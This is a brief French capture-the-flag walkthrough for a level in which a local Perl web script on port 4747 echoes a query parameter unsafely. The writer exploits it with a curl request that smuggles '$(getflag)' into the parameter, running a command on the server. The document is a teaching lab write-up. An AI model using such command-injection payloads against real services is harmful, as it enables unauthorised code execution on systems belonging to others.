```bash
ls
```
--> On a un fichier .pl

```bash
cat level04.pl
```

--> On obtient le code qui est execute.

On a un serveur qui tourne en localhost sur le port **4747**.
On a acces a la commande curl, nous pouvons donc set x de la facon suivante:

```bash
curl "http://localhost:4747?x=test"
```

--> On veut executer getflag dans le code, cependant il y a un echo, nous devons donc faire passer une commande dans ce dernier (impossible d'en faire passer 2 car $y = $_[0]).

On fait donc: `curl "http://localhost:4747?x=\$(getflag)"`

--> Le \ permet d'executer getflag dans le file plutot que dans notre terminal.

On obtient donc le flag et tout est bon.

